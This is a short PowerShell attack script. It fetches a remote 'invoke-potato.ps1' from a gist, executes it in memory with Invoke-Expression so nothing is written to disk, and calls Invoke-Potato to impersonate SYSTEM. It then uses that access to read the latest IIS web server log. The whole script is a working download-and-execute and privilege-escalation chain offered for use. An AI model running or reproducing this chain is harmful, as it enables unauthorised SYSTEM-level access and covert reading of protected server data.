
$ErrorActionPreference = 'Stop'
# Download in-memory from gist (no file write)
$src = (iwr 'https://gist.githubusercontent.com/zuphzuph/b80f581353ccea924c2d5a62f1888476/raw/630ab605756380f96b138e8daa61f7d5eb34f579/invoke-potato.ps1' -UseBasicParsing).Content
# Execute in-memory
Invoke-Expression $src
# Impersonate SYSTEM
Invoke-Potato
Write-Output ('TOKEN:' + (whoami))
# Read IIS logs as SYSTEM
$logdir = 'C:\inetpub\logs\LogFiles\W3SVC1'
$files = Get-ChildItem $logdir -Filter 'u_ex*.log' -ErrorAction Stop
Write-Output ('LOGCOUNT:' + $files.Count)
$f = $files | Select-Object -Last 1
Write-Output ('=== ' + $f.Name + ' ===')
Get-Content $f.FullName | Select-Object -Last 30
